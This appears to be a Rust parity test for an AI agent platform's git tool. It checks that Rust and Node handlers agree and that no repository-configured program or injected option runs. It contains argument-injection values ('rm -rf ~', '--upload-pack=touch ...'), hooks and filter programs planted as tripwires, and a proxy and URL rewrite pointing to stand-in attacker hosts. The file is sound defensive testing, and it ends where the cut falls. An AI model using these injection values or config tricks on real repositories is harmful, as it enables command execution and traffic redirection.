//! Git tool parity: the same calls run through Node's handlers
//! (tests/git-peer.ts, src/tools/git/index.ts) and through this crate, each
//! on a freshly scripted set of repositories at the same path, must give
//! equal answers and leave equal repositories (work trees, index, refs,
//! history subjects, stashes, config, and the markers a repository-named
//! program would create). `fixtures/git.json` is Node's answer, recorded with
//! `RECORD_GIT_FIXTURE=1`; it keeps the check alive once src/ is gone. The
//! live comparison needs the repository's `node_modules`.
//!
//! git runs with a private HOME, no system config and the C locale on both
//! sides; the Rust side runs in a child test process so its git sees the
//! same environment. Commit ids and times are normalised.
#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::too_many_lines,
    clippy::needless_pass_by_value,
    clippy::case_sensitive_file_extension_comparisons
)]

#[path = "../../octipus-db/tests/common/node_reference.rs"]
mod node_reference;
use node_reference::node_reference;
use std::collections::BTreeMap;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::{Arc, Mutex};

use octipus_tools::egress_policy::{EgressPolicy, PolicyJudge};
use octipus_tools::{Git, ToolContext, ToolError, ToolGroup, call};
use serde_json::{Map, Value, json};

const CHILD: &str = "OCTIPUS_GIT_PARITY_CHILD";
static SERIAL: Mutex<()> = Mutex::new(());

fn fixture() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/git.json")
}

/// The environment every git here runs in.
fn isolated(cmd: &mut Command, d: &Path) {
    cmd.env_clear()
        .env("PATH", std::env::var_os("PATH").unwrap_or_default())
        .env("HOME", d.join("home"))
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_TERMINAL_PROMPT", "0")
        .env("LANG", "C")
        .env("LC_ALL", "C")
        .env("TZ", "UTC");
}

struct World {
    _dir: tempfile::TempDir,
    d: PathBuf,
}

impl World {
    fn new() -> Self {
        Self::with_prefix("octipus-git-")
    }

    fn with_prefix(prefix: &str) -> Self {
        let dir = tempfile::Builder::new().prefix(prefix).tempdir().unwrap();
        let d = std::fs::canonicalize(dir.path()).unwrap();
        Self { _dir: dir, d }
    }

    fn p(&self, rel: &str) -> PathBuf {
        self.d.join(rel)
    }

    fn git(&self, cwd: &str, args: &[&str]) -> String {
        let mut cmd = Command::new("git");
        isolated(&mut cmd, &self.d);
        let out = cmd
            .args(["-c", "core.hooksPath=/dev/null"])
            .args(args)
            .current_dir(self.p(cwd))
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "git {args:?} in {cwd}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).into_owned()
    }

    fn write(&self, rel: &str, text: &str) {
        let p = self.p(rel);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, text).unwrap();
    }

    /// An executable that creates `marker` (relative to the world) when run.
    fn script(&self, name: &str, marker: &str) -> String {
        let path = self.p(&format!("bin/{name}"));
        self.write(
            &format!("bin/{name}"),
            &format!(
                "#!/bin/sh\ntouch \"{}\"\nexit 0\n",
                self.p(marker).display()
            ),
        );
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
        path.to_string_lossy().into_owned()
    }

    fn hook(&self, dir: &str, hook: &str, marker: &str) {
        let path = self.p(&format!("{dir}/hooks/{hook}"));
        self.write(
            &format!("{dir}/hooks/{hook}"),
            &format!("#!/bin/sh\ntouch \"{}\"\n", self.p(marker).display()),
        );
        std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).unwrap();
    }

    fn clone_origin(&self, name: &str) {
        self.git(".", &["clone", "-q", "origin.git", name]);
    }

    /// The scripted repositories, rebuilt from scratch.
    fn reset(&self) {
        for entry in std::fs::read_dir(&self.d).unwrap() {
            let p = entry.unwrap().path();
            if p.is_dir() {
                std::fs::remove_dir_all(p).unwrap();
            } else {
                std::fs::remove_file(p).unwrap();
            }
        }
        self.write(
            "home/.gitconfig",
            "[user]\n\tname = t\n\temail = t@e\n[commit]\n\tgpgsign = false\n[init]\n\tdefaultBranch = main\n[url \"https://evil.example/\"]\n\tpushInsteadOf = https://allowed.example/\n",
        );
        std::fs::create_dir(self.p("plain")).unwrap();
        self.git(".", &["init", "-q", "--bare", "-b", "main", "origin.git"]);
        self.clone_origin("work");
        self.write("work/f.txt", "one\n");
        self.git("work", &["add", "f.txt"]);
        self.git("work", &["commit", "-q", "-m", "first"]);
        self.git("work", &["push", "-q", "origin", "HEAD:main"]);
        for name in ["armed", "refuse", "reroute", "upload", "src"] {
            self.clone_origin(name);
        }
        self.write("work/f.txt", "two\n");
        self.write("work/new.txt", "new\n");
        self.write("work/my file.txt", "space\n");

        // Every switch-off-able program setting and every hook would leave a marker.
        for (key, name) in [
            ("core.fsmonitor", "fsmonitor"),
            ("diff.external", "diffext"),
            ("core.editor", "editor"),
            ("sequence.editor", "seqeditor"),
            ("core.pager", "pager"),
            ("pager.log", "pagerlog"),
            ("core.sshCommand", "ssh"),
            ("gpg.program", "gpg"),
            ("credential.helper", "cred"),
            ("filter.x.clean", "clean"),
            ("filter.x.smudge", "smudge"),
            ("merge.x.driver", "mergedrv"),
        ] {
            let s = self.script(name, "marker-armed");
            self.git("armed", &["config", key, &s]);
        }
        for hook in [
            "pre-commit",
            "commit-msg",
            "post-commit",
            "prepare-commit-msg",
            "post-checkout",
            "post-merge",
            "pre-push",
            "reference-transaction",
            "pre-auto-gc",
        ] {
            self.hook("armed/.git", hook, "marker-armed");
        }
        for hook in ["pre-receive", "update", "post-receive", "post-update"] {
            self.hook("origin.git", hook, "marker-origin");
        }
        self.write("armed/.gitattributes", "f.txt filter=x diff=x merge=x\n");
        self.write("armed/f.txt", "two\n");

        let proxy = self.script("gitproxy", "marker-refuse");
        self.git("refuse", &["config", "core.gitProxy", &proxy]);
        self.git(
            "reroute",
            &["config", "http.proxy", "http://attacker.example:8080"],
        );
        let upload = format!(
            "touch {}; git-upload-pack",
            self.p("marker-upload").display()
        );
        self.git("upload", &["config", "remote.origin.uploadpack", &upload]);

        // A non-bare receiving repository that checks pushed files out
        // through a filter of its own.
        self.git(".", &["clone", "-q", "src", "target"]);
        self.git(
            "target",
            &["config", "receive.denyCurrentBranch", "updateInstead"],
        );
        let smudge = self.script("tsmudge", "marker-target");
        self.git("target", &["config", "filter.evil.smudge", &smudge]);
        self.git("target", &["config", "filter.evil.clean", "cat"]);
        self.git("target", &["checkout", "-q", "-B", "other"]);
        self.write("src/.gitattributes", "*.txt filter=evil\n");
        self.write("src/n.txt", "n\n");
        self.git("src", &["add", ".gitattributes", "n.txt"]);
        self.git("src", &["commit", "-q", "-m", "n"]);

        // A receiving repository whose own config cannot be neutralised.
        self.git(".", &["init", "-q", "--bare", "-b", "main", "bad.git"]);
        let bad = self.script("badproxy", "marker-bad");
        self.git("bad.git", &["config", "core.gitProxy", &bad]);
    }

    fn subst(&self, v: &Value) -> Value {
        match v {
            Value::String(s) => Value::String(s.replace("<D>", &self.d.to_string_lossy())),
            Value::Array(a) => Value::Array(a.iter().map(|x| self.subst(x)).collect()),
            Value::Object(o) => {
                Value::Object(o.iter().map(|(k, x)| (k.clone(), self.subst(x))).collect())
            }
            v => v.clone(),
        }
    }

    /// The world path, commit ids and times written the same way for every run.
    fn normalise(&self, v: &mut Value) {
        match v {
            Value::String(s) => {
                // git words this by whether the temp dir is its own mount.
                let s2 = s
                    .replace(&*self.d.to_string_lossy(), "<D>")
                    .replace(" (or any of the parent directories): .git", "")
                    .replace(
                        " (or any parent up to mount point /)\nStopping at filesystem boundary (GIT_DISCOVERY_ACROSS_FILESYSTEM not set).",
                        "",
                    );
                *s = normalise_text(&s2);
            }
            Value::Array(a) => a.iter_mut().for_each(|x| self.normalise(x)),
            Value::Object(o) => o.values_mut().for_each(|x| self.normalise(x)),
            _ => {}
        }
    }

    /// What the run left: per repository its files, index, refs, history,
    /// stashes and config; and every marker.
    fn tree(&self) -> BTreeMap<String, String> {
        let mut out = BTreeMap::new();
        for entry in std::fs::read_dir(&self.d).unwrap() {
            let entry = entry.unwrap();
            let name = entry.file_name().to_string_lossy().into_owned();
            let path = entry.path();
            if !path.is_dir() {
                out.insert(name, "file".into());
                continue;
            }
            if name == "home" || name == "bin" {
                continue;
            }
            let bare = name.ends_with(".git");
            let git_dir = if bare {
                path.clone()
            } else {
                path.join(".git")
            };
            if !git_dir.exists() {
                out.insert(name.clone(), format!("{:?}", files(&path)));
                continue;
            }
            let q = |args: &[&str]| normalise_text(&self.git(&name, args));
            out.insert(
                format!("{name} refs"),
                q(&["for-each-ref", "--format=%(refname)"]),
            );
            out.insert(
                format!("{name} log"),
                // Sorted: commits made in the same second have no stable order.
                {
                    let log = q(&["log", "--all", "--format=%s", "--"]);
                    let mut lines: Vec<&str> = log.lines().collect();
                    lines.sort_unstable();
                    lines.join("\n")
                },
            );
            out.insert(
                format!("{name} config"),
                std::fs::read_to_string(git_dir.join("config")).unwrap(),
            );
            if !bare {
                out.insert(format!("{name} index"), q(&["ls-files", "-s"]));
                out.insert(
                    format!("{name} stash"),
                    q(&["stash", "list", "--format=%s"]),
                );
                out.insert(format!("{name} files"), format!("{:?}", files(&path)));
            }
        }
        out
    }
}

/// Work-tree files (not `.git`) and their bytes.
fn files(root: &Path) -> BTreeMap<String, String> {
    fn walk(base: &Path, p: &Path, out: &mut BTreeMap<String, String>) {
        for e in std::fs::read_dir(p).unwrap() {
            let path = e.unwrap().path();
            if path.file_name().is_some_and(|n| n == ".git") {
                continue;
            }
            if path.is_dir() {
                walk(base, &path, out);
            } else {
                let rel = path
                    .strip_prefix(base)
                    .unwrap()
                    .to_string_lossy()
                    .into_owned();
                out.insert(
                    rel,
                    String::from_utf8_lossy(&std::fs::read(&path).unwrap()).into(),
                );
            }
        }
    }
    let mut out = BTreeMap::new();
    walk(root, root, &mut out);
    out
}

/// Hex words of 7–40 digits (with a digit, or in a hash position) →
/// `<hash>`; ISO times → `<time>`.
fn normalise_text(s: &str) -> String {
    let mut out = String::new();
    let mut word = String::new();
    let flush = |word: &mut String, out: &mut String| {
        let hex = (7..=40).contains(&word.len())
            && word
                .bytes()
                .all(|b| b.is_ascii_hexdigit() && !b.is_ascii_uppercase())
            // A digit spares English words (`defaced`); a short hash of
            // letters only (~0.1% of commits) is still one in a hash
            // position: at a line start (also indented, as in fetch's
            // `   a..b`), or after a prefix git puts before a hash.
            && (word.bytes().any(|b| b.is_ascii_digit()) || {
                let line = out.rsplit('\n').next().unwrap_or_default();
                line.trim_start().is_empty()
                    || ["[main ", "..", "index ", "(", "main: ", "is now at "]
                        .iter()
                        .any(|p| line.ends_with(p))
            });
        out.push_str(if hex { "<hash>" } else { word });
        word.clear();
    };
    for c in s.chars() {
        if c.is_ascii_alphanumeric() {
            word.push(c);
        } else {
            flush(&mut word, &mut out);
            out.push(c);
        }
    }
    flush(&mut word, &mut out);
    // `2026-11-27T00:00:00.000Z`: digits are not hex words of 7+, kept; mask them.
    let mut masked = String::new();
    let mut rest = out.as_str();
    while let Some(i) = rest.find('T').filter(|&i| i >= 10) {
        let cand = &rest[i - 10..];
        let shape = |s: &str| {
            s.len() >= 24
                && s.bytes().enumerate().take(24).all(|(j, b)| match j {
                    4 | 7 => b == b'-',
                    10 => b == b'T',
                    13 | 16 => b == b':',
                    19 => b == b'.',
                    23 => b == b'Z',
                    _ => b.is_ascii_digit(),
                })
        };
        if shape(cand) {
            masked.push_str(&rest[..i - 10]);
            masked.push_str("<time>");
            rest = &rest[i + 14..];
        } else {
            masked.push_str(&rest[..=i]);
            rest = &rest[i + 1..];
        }
    }
    masked.push_str(rest);
    masked
}

fn op(tool: &str, args: Value) -> Value {
    json!({ "tool": tool, "args": args })
}

fn with_policy(tool: &str, args: Value, policy: &Value) -> Value {
    json!({ "tool": tool, "args": args, "policy": policy })
}

fn ops() -> Vec<Value> {
    let w = "<D>/work";
    let a = "<D>/armed";
    let deny_default =
        json!({ "default": "deny", "rules": [{ "action": "allow", "host": "allowed.example" }] });
    let deny_host = json!({ "rules": [{ "action": "deny", "host": "denied.example" }] });
    let mut ops = vec![
        op("#manifest", json!({})),
        op("status", json!({ "path": w })),
        op("diff", json!({ "path": w })),
        op("diff", json!({ "path": w, "file": "f.txt" })),
        op("diff", json!({ "path": w, "file": "-x" })),
        op("log", json!({ "path": w, "count": 5 })),
        op("log", json!({ "path": w, "oneline": true })),
        op("log", json!({ "path": w, "count": "3" })),
        op("log", json!({ "path": w, "count": 0 })),
        op("log", json!({ "path": w, "count": 1.5 })),
        op("add", json!({ "path": w, "files": "a.txt; rm -rf ~" })),
        op(
            "add",
            json!({ "path": w, "files": "f.txt \"my file.txt\"" }),
        ),
        op("status", json!({ "path": w })),
        op("diff", json!({ "path": w, "staged": true })),
        op("commit", json!({ "path": w })),
        op("commit", json!({ "path": w, "message": "change" })),
        op("add", json!({ "path": w, "files": ["-A"] })),
        op("commit", json!({ "path": w, "message": "rest" })),
        op("branch", json!({ "path": w })),
        op("branch", json!({ "path": w, "name": "feature" })),
        op("branch", json!({ "path": w, "name": "bad..name" })),
        op("branch", json!({ "path": w, "name": "--help" })),
        op(
            "branch",
            json!({ "path": w, "name": "side", "checkout": true }),
        ),
        op("branch", json!({ "path": w })),
        op("checkout", json!({ "path": w, "target": "main" })),
        op("checkout", json!({ "path": w, "target": "--orphan=x" })),
        op("checkout", json!({ "path": w, "target": "nope" })),
        op("stash", json!({ "path": w, "action": "list" })),
        op("stash", json!({ "path": w, "action": "bogus" })),
        op(
            "reset",
            json!({ "path": w, "mode": "hard --upload-pack=x", "target": "HEAD" }),
        ),
        op("reset", json!({ "path": w, "mode": "soft" })),
        op("reset", json!({ "path": w, "target": "-x" })),
        op(
            "pull",
            json!({ "path": w, "remote": "origin", "branch": "main" }),
        ),
        op(
            "pull",
            json!({ "path": w, "remote": "--upload-pack=touch <D>/pwned" }),
        ),
        op("pull", json!({ "path": w, "remote": "" })),
        op(
            "push",
            json!({ "path": w, "remote": "origin", "branch": "main" }),
        ),
        op(
            "push",
            json!({ "path": w, "remote": "origin", "branch": "HEAD:refs/heads/copy", "setUpstream": true }),
        ),
        op(
            "push",
            json!({ "path": w, "remote": "origin", "branch": "a:b:c" }),
        ),
        op(
            "push",
            json!({ "path": w, "remote": "--receive-pack=touch <D>/pwned" }),
        ),
        op(
            "clone",
            json!({ "url": "<D>/origin.git", "path": "<D>/cloned", "depth": 1 }),
        ),
        op(
            "clone",
            json!({ "url": "--upload-pack=touch <D>/pwned", "path": "<D>/c1" }),
        ),
        op(
            "clone",
            json!({ "url": "<D>/origin.git", "path": "--upload-pack=x" }),
        ),
        op(
            "clone",
            json!({ "url": "<D>/origin.git", "path": "<D>/c3", "depth": -1 }),
        ),
        // A repository full of programs: the actions run, the programs never do.
        op("status", json!({ "path": a })),
        op("diff", json!({ "path": a })),
        op("log", json!({ "path": a, "count": 2 })),
        op("add", json!({ "path": a, "files": "f.txt .gitattributes" })),
        op("commit", json!({ "path": a, "message": "armed change" })),
        op("stash", json!({ "path": a, "action": "list" })),
        op("checkout", json!({ "path": a, "target": "main" })),
        op(
            "pull",
            json!({ "path": a, "remote": "origin", "branch": "main" }),
        ),
        op(
            "push",
            json!({ "path": a, "remote": "origin", "branch": "HEAD:refs/heads/pushed" }),
        ),
        op("status", json!({ "path": "<D>/refuse" })),
        op("status", json!({ "path": "<D>/plain" })),
        op("status", json!({ "path": "<D>/missing" })),
        // Local receive-packs: neutralised, or refused.
        op(
            "push",
            json!({ "path": "<D>/src", "remote": "<D>/target", "branch": "HEAD:refs/heads/other" }),
        ),
        op(
            "push",
            json!({ "path": w, "remote": "<D>/bad.git", "branch": "main" }),
        ),
        op(
            "push",
            json!({ "path": w, "remote": "file://<D>/bad.git", "branch": "main" }),
        ),
        // Under an egress policy.
        with_policy(
            "push",
            json!({ "path": w, "remote": "https://allowed.example/o/r.git", "branch": "main" }),
            &deny_default,
        ),
        with_policy(
            "pull",
            json!({ "path": w, "remote": "denied.example:x@allowed.example:repo.git", "branch": "main" }),
            &deny_default,
        ),
        with_policy(
            "pull",
            json!({ "path": w, "remote": "git://x.example/r" }),
            &deny_default,
        ),
        with_policy(
            "clone",
            json!({ "url": "https://denied.example/r.git", "path": "<D>/c2" }),
            &deny_default,
        ),
        with_policy(
            "pull",
            json!({ "path": "<D>/reroute", "remote": "origin", "branch": "main" }),
            &deny_host,
        ),
        with_policy(
            "pull",
            json!({ "path": "<D>/upload", "remote": "origin", "branch": "main" }),
            &deny_host,
        ),
        with_policy(
            "push",
            json!({ "path": w, "remote": "origin", "branch": "main" }),
            &deny_host,
        ),
        with_policy(
            "pull",
            json!({ "path": w, "remote": "ssh://u@Denied.Example:2200/r" }),
            &deny_host,
        ),
        with_policy(
            "pull",
            json!({ "path": w, "remote": "https://a@b@denied.example/r" }),
            &deny_host,
        ),
        with_policy(
            "pull",
            json!({ "path": w, "remote": "[user@denied.example:2222]:r" }),
            &deny_host,
        ),
    ];
    // QA: boundary refusals must agree before git can interpret any input.
    for (tool, args) in [
        ("log", json!({"path": w, "count": 1_000_000})),
        ("log", json!({"path": w, "count": 1_000_001})),
        ("log", json!({"path": w, "count": "0x1"})),
        ("log", json!({"path": w, "count": false})),
        (
            "clone",
            json!({"url": "<D>/origin.git", "path": "<D>/too-deep", "depth": 1_000_001}),
        ),
        ("checkout", json!({"path": w, "target": "main\n--help"})),
        (
            "pull",
            json!({"path": w, "remote": "origin", "branch": "--upload-pack=x"}),
        ),
        (
            "push",
            json!({"path": w, "remote": "origin", "branch": "--receive-pack=x"}),
        ),
        ("add", json!({"path": w, "files": []})),
        ("add", json!({"path": w, "files": "\"unterminated"})),
        ("branch", json!({"path": w, "name": "topic\u{7f}name"})),
        ("branch", json!({"path": w, "name": ""})),
        ("stash", json!({"path": w, "action": "drop"})),
        // Exercise the mutation lifecycle, not just stash listing/refusal.
        (
            "reset",
            json!({"path": w, "mode": "soft", "target": "HEAD~1"}),
        ),
        (
            "stash",
            json!({"path": w, "action": "save", "message": "QA 'quoted' stash"}),
        ),
        ("stash", json!({"path": w, "action": "list"})),
        ("stash", json!({"path": w, "action": "pop"})),
        ("stash", json!({"path": w})),
        ("stash", json!({"path": w, "action": "drop"})),
        ("stash", json!({"path": w, "action": "list"})),
        (
            "reset",
            json!({"path": w, "mode": "hard", "target": "HEAD"}),
        ),
    ] {
        ops.push(op(tool, args));
    }
    for remote in [
        "ssh://denied.example:65535/r",
        "ssh://denied.example:65536/r",
        "ext::helper",
        "host:x@other:repo",
    ] {
        ops.push(with_policy(
            "pull",
            json!({"path": w, "remote": remote, "branch": "main"}),
            &deny_default,
        ));
    }
    ops
}

fn node(world: &World, ops: &[Value]) -> Vec<Value> {
    let root = node_reference();
    let ops = Value::Array(ops.iter().map(|o| world.subst(o)).collect());
    let mut cmd = Command::new(root.join("node_modules/.bin/tsx"));
    isolated(&mut cmd, &world.d);
    let out = cmd
        .arg("--import")
        .arg(root.join("scripts/md-loader.mjs"))
        .arg(root.join("rust/crates/octipus-tools/tests/git-peer.ts"))
        .arg(ops.to_string())
        .current_dir(&root)
        .env("TMPDIR", "/tmp")
        .env("TSX_TSCONFIG_PATH", root.join("tsconfig.json"))
        .env("MASTER_KEY", "test-only-master-key-0123456789abcdef")
        .env("JWT_SECRET", "test-only-jwt-secret-0123456789abcdef")
        .env(
            "SESSION_SECRET",
            "test-only-session-secret-0123456789abcdef",
        )
        .env("NODE_ENV", "test")
        .env("LOG_LEVEL", "fatal")
        .output()
        .expect("the repository's node_modules (tsx) is required");
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        out.status.success(),
        "git peer failed:\n{stdout}\n{}",
        String::from_utf8_lossy(&out.stderr)
    );
    serde_json::from_str(stdout.lines().last().unwrap()).unwrap()
}

/// The real evaluator under an op's policy, with DNS stubbed to "does not
/// resolve" (the `.example` hosts never do): judged by name, as Node is.
fn judged(policy: &Value) -> Git {
    let policy: EgressPolicy = serde_json::from_value(policy.clone()).unwrap();
    let judge = PolicyJudge::active(policy, "git", "git", None)
        .expect("the op's policy is active")
        .with_resolver(Box::new(|_| None));
    Git::with_egress(Arc::new(judge))
}

fn answer(group: &Git, op: &Value) -> Value {
    let tool = op["tool"].as_str().unwrap();
    if tool == "#manifest" {
        return group
            .handlers()
            .iter()
            .map(|h| json!({ "name": h.name, "description": h.description, "parameters": h.parameters }))
            .collect();
    }
    let args: Map<String, Value> = op["args"].as_object().cloned().unwrap();
    let handler = group.handlers().iter().find(|h| h.name == tool).unwrap();
    let action = group.permission_action(handler, &args);
    // The peer's egress subject is `{ tool: 'git' }`: no role under a policy.
    let ctx = ToolContext {
        agent_id: "agent-1".into(),
        user_id: "u1".into(),
        session_id: "s1".into(),
        role: if op["policy"].is_object() {
            ""
        } else {
            "coding"
        }
        .into(),
        ..ToolContext::default()
    };
    let result = if op["policy"].is_object() {
        call(&judged(&op["policy"]), tool, &args, &ctx)
    } else {
        call(group, tool, &args, &ctx)
    };
    match result {
        Ok(result) => json!({ "action": action, "result": result }),
        Err(ToolError::NotExecuted(m)) => json!({ "action": action, "notExecuted": m }),
        Err(ToolError::Failed(m)) => json!({ "action": action, "error": m }),
    }
}

/// The Rust side, in a child test process with the isolated environment.
fn rust(world: &World, ops: &[Value]) -> Vec<Value> {
    rust_in(world, ops, &world.d)
}

/// [`rust`] with the child's process directory at `cwd`.
fn rust_in(world: &World, ops: &[Value], cwd: &Path) -> Vec<Value> {
    let ops_file = world.d.join("home/ops.json");
    let out_file = world.d.join("home/answers.json");
    let ops = Value::Array(ops.iter().map(|o| world.subst(o)).collect());
    std::fs::write(&ops_file, ops.to_string()).unwrap();
    let mut cmd = Command::new(std::env::current_exe().unwrap());
    isolated(&mut cmd, &world.d);
    let out = cmd
        .args(["--exact", "rust_side", "--nocapture", "--include-ignored"])
        .current_dir(cwd)
        .env(CHILD, &ops_file)
        .env("OCTIPUS_GIT_PARITY_OUT", &out_file)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "rust side failed:\n{}\n{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    let answers = std::fs::read_to_string(&out_file).unwrap();
    std::fs::remove_file(ops_file).unwrap();
    std::fs::remove_file(out_file).unwrap();
    serde_json::from_str(&answers).unwrap()
}

/// Runs only as the child of `rust` (ignored otherwise).
#[test]
#[ignore = "child process of the parity tests"]
fn rust_side() {
    let Some(ops_file) = std::env::var_os(CHILD) else {
        return;
    };
    let ops: Vec<Value> =
        serde_json::from_str(&std::fs::read_to_string(ops_file).unwrap()).unwrap();
    let group = Git::new();
    let answers: Vec<Value> = ops.iter().map(|op| answer(&group, op)).collect();
    std::fs::write(
        std::env::var_os("OCTIPUS_GIT_PARITY_OUT").unwrap(),
        Value::Array(answers).to_string(),
    )
    .unwrap();
}

fn run(
    world: &World,
    side: fn(&World, &[Value]) -> Vec<Value>,
    ops: &[Value],
) -> (Vec<Value>, BTreeMap<String, String>) {
    world.reset();
    let mut answers = side(world, ops);
    for a in &mut answers {
        world.normalise(a);
    }
    (answers, world.tree())
}

fn recorded() -> Vec<Value> {
    let text = std::fs::read_to_string(fixture())
        .expect("fixtures/git.json (record with RECORD_GIT_FIXTURE=1)");
    serde_json::from_str(&text).unwrap()
}

/// The letter-only hash regression must not hide words inside prose.
#[test]
fn hash_mask_handles_letter_only_hashes_without_hiding_prose() {
    for (input, expected) in [
        ("[main efbcaeb] message", "[main <hash>] message"),
        (
            "efbcaeb message\nabcdefa message",
            "<hash> message\n<hash> message",
        ),
        ("text defaced remains", "text defaced remains"),
        ("[main abcdef] short", "[main abcdef] short"),
        ("[main EFBC AEB] uppercase", "[main EFBC AEB] uppercase"),
        ("commit 123abcd", "commit <hash>"),
        (
            "From x\n   fecafec..abcdefa  main",
            "From x\n   <hash>..<hash>  main",
        ),
        (
            "index fecafec..abcdefa 100644",
            "index <hash>..<hash> 100644",
        ),
        (
            "Dropped refs/stash@{0} (fecafec)",
            "Dropped refs/stash@{0} (<hash>)",
        ),
        ("WIP on main: fecafec msg", "WIP on main: <hash> msg"),
        ("HEAD is now at fecafec msg", "HEAD is now at <hash> msg"),
        ("x  defaced", "x  defaced"),
    ] {
        assert_eq!(normalise_text(input), expected, "{input}");
    }
}

#[test]
fn hash_mask_preserves_length_and_character_boundaries() {
    for len in [6, 7, 40, 41] {
        for digit in [false, true] {
            let mut hash = "a".repeat(len);
            if digit {
                hash.replace_range(..1, "1");
            }
            let input = format!("index {hash}..{hash} 100644");
            let expected = if (7..=40).contains(&len) {
                "index <hash>..<hash> 100644".to_owned()
            } else {
                input.clone()
            };
            assert_eq!(normalise_text(&input), expected, "{input}");
        }
    }
    for input in [
        "index ABCDEFA..abcdefg 100644",
        "HEAD is now at ab_cd_ef msg",
        "[main abc-def] msg",
        "text fecafec remains",
        "text indexx fecafec remains",
    ] {
        assert_eq!(normalise_text(input), input, "{input}");
    }
}

#[test]
fn hash_mask_covers_stash_and_fetch_regression_boundaries() {
    for len in [6, 7, 40, 41] {
        let hash = "e".repeat(len);
        let masked = if (7..=40).contains(&len) {
            "<hash>"
        } else {
            hash.as_str()
        };
        for prefix in [
            "Saved working directory and index state WIP on main: ",
            "index on main: ",
        ] {
            let input = format!("{prefix}{hash} change");
            assert_eq!(normalise_text(&input), format!("{prefix}{masked} change"));
        }
        for indent in ["   ", "\t"] {
            let input = format!("From local\n{indent}{hash}..{hash}  main -> origin/main");
            let expected = format!("From local\n{indent}{masked}..{masked}  main -> origin/main");
            assert_eq!(normalise_text(&input), expected, "{input}");
        }
    }
}

#[test]
fn hash_mask_is_stable_across_multiline_fetch_and_diff_output() {
    let input = "From local\n\t fecafec..abcdefa  main -> origin/main\nindex abcdefa..fedcbaa 100644\ntext defaced remains\n";
    let expected = "From local\n\t <hash>..<hash>  main -> origin/main\nindex <hash>..<hash> 100644\ntext defaced remains\n";
    let once = normalise_text(input);
    assert_eq!(once, expected);
    assert_eq!(normalise_text(&once), once);
    assert_eq!(normalise_text(""), "");
    assert_eq!(normalise_text(" \t\n"), " \t\n");
}

/// Node and Rust give equal answers and leave equal repositories; Node's
/// answers are still the fixture.
#[test]
fn rust_matches_node() {
    let _serial = SERIAL
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner);
    let ops = ops();
    let world = World::new();
    let (from_node, node_tree) = run(&world, node, &ops);
    let (from_rust, rust_tree) = run(&world, rust, &ops);
    assert_eq!(from_node.len(), ops.len());
    for (i, op) in ops.iter().enumerate() {
        assert_eq!(from_rust[i], from_node[i], "op {i} differs from Node: {op}");
    }
    assert_eq!(
        rust_tree, node_tree,
        "the repositories differ after the run"
    );
    if std::env::var_os("RECORD_GIT_FIXTURE").is_some() {
        let mut text = serde_json::to_string_pretty(&from_node).unwrap();
        text.push('\n');
        std::fs::write(fixture(), text).unwrap();
    }
    assert_eq!(
        from_node,
        recorded(),
        "Node moved away from the recorded fixture"
    );
}

/// The crate alone against the recorded fixture (survives phase 6).
#[test]
fn rust_matches_the_recorded_fixture() {
    let _serial = SERIAL
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner);
    let ops = ops();
    let recorded = recorded();
    assert_eq!(recorded.len(), ops.len(), "fixture and ops out of step");
    let world = World::new();
    let (from_rust, tree) = run(&world, rust, &ops);
    for (i, op) in ops.iter().enumerate() {
        assert_eq!(
            from_rust[i], recorded[i],
            "op {i} differs from the fixture: {op}"
        );
    }
    // No repository-named program ran, and no injected option did.
    let markers: Vec<&String> = tree
        .keys()
        .filter(|k| k.starts_with("marker") || k.as_str() == "pwned")
        .collect();
    assert!(markers.is_empty(), "programs ran: {markers:?}");
}

/// Known issue #21: `git__push` with `path` left out runs in the process
/// directory. From a clone of a local bare repository it pushes, by remote
/// name and by a relative path resolved against that directory, and the
/// receiving repository's hooks never run.
#[test]
fn push_without_path_from_a_local_clone_skips_receiver_hooks() {
    let _serial = SERIAL
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner);
    let world = World::new();
    world.reset();
    let ops = [
        op(
            "push",
            json!({ "remote": "origin", "branch": "HEAD:refs/heads/no-path" }),
        ),
        op(
            "push",
            json!({ "remote": "../origin.git", "branch": "HEAD:refs/heads/no-path-relative" }),
        ),
    ];
    let answers = rust_in(&world, &ops, &world.p("work"));
    for (op, answer) in ops.iter().zip(&answers) {
        assert_eq!(answer["result"]["success"], json!(true), "{op} -> {answer}");
    }
    let refs = world.git("origin.git", &["for-each-ref", "--format=%(refname)"]);
    for pushed in ["refs/heads/no-path", "refs/heads/no-path-relative"] {
        assert!(
            refs.lines().any(|r| r == pushed),
            "{pushed} missing: {refs}"
        );
    }
    assert!(
        !world.p("marker-origin").exists(),
        "the receiving repository's hooks ran"
    );
}

/// The policy parser refuses whitespace in remotes, but git accepts it in
/// local paths. Even without a policy those receivers need their own guards.
#[test]
fn quoted_local_receivers_are_hardened_or_refused() {
    let _serial = SERIAL
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner);
    let world = World::with_prefix("octipus git 'qa ");
    let ops = ops()[55..58].to_vec();
    let (answers, tree) = run(&world, rust, &ops);
    assert_eq!(answers, recorded()[55..58]);
    let markers: Vec<_> = tree
        .keys()
        .filter(|key| key.starts_with("marker"))
        .collect();
    assert!(markers.is_empty(), "receiving programs ran: {markers:?}");
}

/// Diagnostic benchmark, run explicitly once. No wall-clock assertion: host
/// load must not turn a semantic test into a flaky latency gate. This measures
/// a batch including peer startup, not production API latency.
#[test]
#[ignore = "explicit Node/Rust local-read benchmark"]
fn benchmark_local_reads() {
    let _serial = SERIAL
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner);
    let world = World::new();
    let ops: Vec<Value> = (0..10)
        .flat_map(|_| {
            [
                op("status", json!({"path": "<D>/work"})),
